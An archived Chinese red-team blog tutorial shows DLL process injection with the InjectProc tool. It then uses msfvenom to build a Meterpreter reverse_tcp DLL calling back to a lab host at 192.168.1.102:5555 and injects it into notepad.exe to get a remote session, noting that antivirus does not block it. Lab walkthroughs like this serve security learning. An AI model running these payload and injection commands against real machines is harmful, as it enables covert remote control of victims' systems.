---
title: InjectProc&Metasploit
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/InjectProc.html
published_at: '2017-06-04'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Metasploit
summary: 流程注入是一种非常受欢迎的方法来隐藏代码的恶意行为，并被恶意软件作者大量使用。 有几种技术，通常使用：DLL注入，过程替换（也称为工艺空心），钩注射和APC注射。 大多数使用相同的Windows API函数：OpenProcess，VirtualAllocEx，WriteProcessMemory，有关这些功能的详细信...
license: 版权归原作者所有
content_hash: sha256:b61190a05c32941763b66e3274338267890f10e7c96cbf8e50edb1e1c757283a
---

> **原文标题**：InjectProc&Metasploit
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/InjectProc.html>
> **发布日期**：2017-06-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496580960878.jpg)

## 视频演示：

## InjectProc

流程注入是一种非常受欢迎的方法来隐藏代码的恶意行为，并被恶意软件作者大量使用。

有几种技术，通常使用：DLL注入，过程替换（也称为工艺空心），钩注射和APC注射。

大多数使用相同的Windows API函数：OpenProcess，VirtualAllocEx，WriteProcessMemory，有关这些功能的详细信息，请使用MSDN。
&nbsp;

## DLL注入：

打开目标进程。
分配空间
将代码写入远程进程。
执行远程代码。
&nbsp;
具体可以看看github内容介绍。
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496581431258.jpg)

&nbsp;
我看了大牛的视频自己学着模仿了一下
使用的InjectProc.exe在cmd运行

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496581536842.jpg)

&nbsp;
这位大牛在视频中演示四个部分 ，我自己也尝试了模仿了其中的一段，觉得不错，我将自己经验分享给各位。
首先我使用的是—— InjectProc.exe dll_inj path/to/dll.dll notepad.exe
&nbsp;
首先下载到我的桌面，<https://github.com/secrary/InjectProc> ，和下载InjectProc.exe，是那位大牛制作完成的。
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496582442573.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496582390129.jpg)

&nbsp;

## 0x01

首先打开我们的cmd 进入 InjectProc 目录当中，我们可以看到的目录。
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496582636284.jpg)

&nbsp;
我们运行InjectProc.exe，并且使用dll_inj 参数，加上xxx.dll的路径 ，加上要注入的进程
InjectProc.exe dll_inj path/to/dll.dll notepad.exe。
在这里我们使用InjectProc\test_files目录中的

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496583170345.jpg)

，并且我们随机打开一个进程如记事本进程。
使用以下命令：得到 mbox.exe—-InjectProc弹框。并杀软未拦截的情况
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496583297150.jpg)

&nbsp;

## 0x02

那么我们可以想到前阵子NSA 的工具包 使用msf生成的dll，得到会话。那么我们可以做下以下实验。
首先我们使用msfvenom 生成dll

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.102 LPORT=5555 -f dll >demon.dll
```

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496583594241.jpg)

&nbsp;
以及打开我们的msf开启监听

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496583722323.jpg)

&nbsp;
那么我们将生成好的dll 丢到InjectProc目录中的随便一个文件中，比如我丢到InjectProc\test_files中

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496584076334.jpg)

&nbsp;
使用以下命令,并且打开记事本。
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496584220484.jpg)

&nbsp;
得到最终会话

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1496580960878.jpg)

&nbsp;
&nbsp;
&nbsp;
视频资料：<https://www.youtube.com/watch?v=GT9nBuXatmU> InjectProc | Process Injection Techniques | Malware
<https://www.pinterest.com/penetrationtesting/>
<https://github.com/secrary/InjectProc> github
